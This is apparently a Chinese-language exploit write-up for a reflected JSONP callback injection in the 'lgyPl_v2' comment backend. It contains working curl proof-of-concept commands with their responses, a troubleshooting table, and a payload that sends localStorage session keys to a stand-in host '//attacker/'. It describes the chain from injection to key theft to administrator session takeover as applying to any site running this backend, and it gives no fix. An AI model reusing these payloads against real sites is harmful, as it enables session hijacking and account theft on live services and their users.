# lgyPl 评论后端 JSONP callback 反射注入（record / state / login）

## 原理与判据

评论引擎 `lgyPl_v2` 的所有 `/com/*.html` 接口都是 JSONP 形态：

```
GET /com/record.html?callback=<X>&id=320
→ HTTP 200
  content-type: application/javascript

  X({"data":[...],"page":1,...});
```

`callback` 的值被**原样**拼进响应体首部，无字符过滤、无长度限制。把 X 写成
`function(){ ... }//`，`//` 会把紧随其后的 `({"data":...});` 整段注释掉，响应体于是成为
一段合法的顶层 JS。宿主落地页的评论模块用 `<script src="...record.html?callback=...">`
加载该 URL，脚本就会在**加载页的上下文里**执行。

关键判据：

- `content-type: application/javascript`，响应首部逐字节出现注入的代码；
- 注入代码后必须跟 `//`，否则原始 JSONP 括号会形成语法错误；
- `<script>alert(1)</script>` 这类**标签式 payload 无效**——CT 不是 HTML，页面不会再做一次
  HTML 解析，`<script>` 只会被当作标识符的一部分。必须函数式。

## 前置条件

- 后端基址从落地页 HTML 的评论模块脚本里 grep：形如 `https://com1.<hash>.com/com/`
  （`com2.<hash>.com` 同源同数据，可互换）。
- `record.html` / `login.html`：无需登录、无需 Cookie。
- `state.html`：需要一个任意有效 `ck`（会话 key）；不带 ck 时 callback 仍被反射，只是返回
  未登录业务体，足够证明反射。
- com1 本身不校验 UA；但主站对桌面 UA 403，统一带 iPhone UA 避免踩坑：
  `Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1`

## 复现

```bash
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1'
B='https://com1.<hash>.com/com'

# 1) 一发定性：record.html，无登录
curl -sk -G "$B/record.html" \
  --data-urlencode 'callback=function(){alert(1)}//' \
  --data-urlencode 'orderby=0' \
  --data-urlencode 'id=320' \
  -H "User-Agent: $UA"
```

实际响应（HTTP 200，content-type: application/javascript）：

```
function(){alert(1)}//({"data":[{"id":34038146,...}],"page":1,...});
```

```bash
# 2) 带会话：state.html（响应里有 username / role / islogin，可被脚本读走）
curl -sk -G "$B/state.html" \
  --data-urlencode 'callback=function(){alert(2)}//' \
  --data-urlencode 'id=320' \
  --data-urlencode 'ck=<任意有效key>' \
  -H "User-Agent: $UA"
```

```
function(){alert(2)}//({"msg":"success","code":0,"data":{"username":"小编","role":0,"islogin":1}});
```

```bash
# 3) 对照组：标签式 payload —— 证明只回显、不执行
curl -sk -G "$B/record.html" \
  --data-urlencode 'callback=<script>alert(4)</script>' \
  --data-urlencode 'id=320' -H "User-Agent: $UA"
# → <script>alert(4)</script>({"data":[],...})
```

## 真实利用形态

会话 key 只落在 `localStorage`（无 Cookie / 无 HttpOnly，见同后端条目），xd 域内脚本：

```javascript
callback=function(){new Image().src='//attacker/?k='+encodeURIComponent(JSON.stringify(localStorage))}//
```

因为本接口是跨域 `<script>` 加载，注入代码运行在 **com 域**，可读的是 com 域的
localStorage（正是会话 key 与 state.html 的身份信息），不是落地页域的。因此取会话要走
state.html 回读 + localStorage 直读这条路，拿到 key 后在 com 域自行带上即可。

## 失败排查

| 现象 | 原因 |
|---|---|
| 响应里出现字面量 `<script>...</script>(` | 用了标签式 payload，CT 是 application/javascript |
| 403 | 没带 iPhone UA |
| 语法错误 / 打不开 | callback 少了结尾 `//`，原始 JSONP 括号没被注释掉 |
| state.html 返回未登录 | 缺 `ck`；反射部分仍成立，补一个有效 key 再验身份字段 |
| callback 写 `?` 后注入不生效 | `?` 只做包裹，`?()` 不是合法语句 |

## 危害定位

低危：需要诱导受害者（或管理端）打开受控 URL 才能执行；单次反射、无持久化。但同后端会话
key 不可撤销且存在 localStorage，配合 `state.html` 可直接完成"注入→取 key→接管会话"链路，
管理员访问时即等于后台会话被拿走。适用于任意 lgyPl_v2 站群的 com1/com2 后端。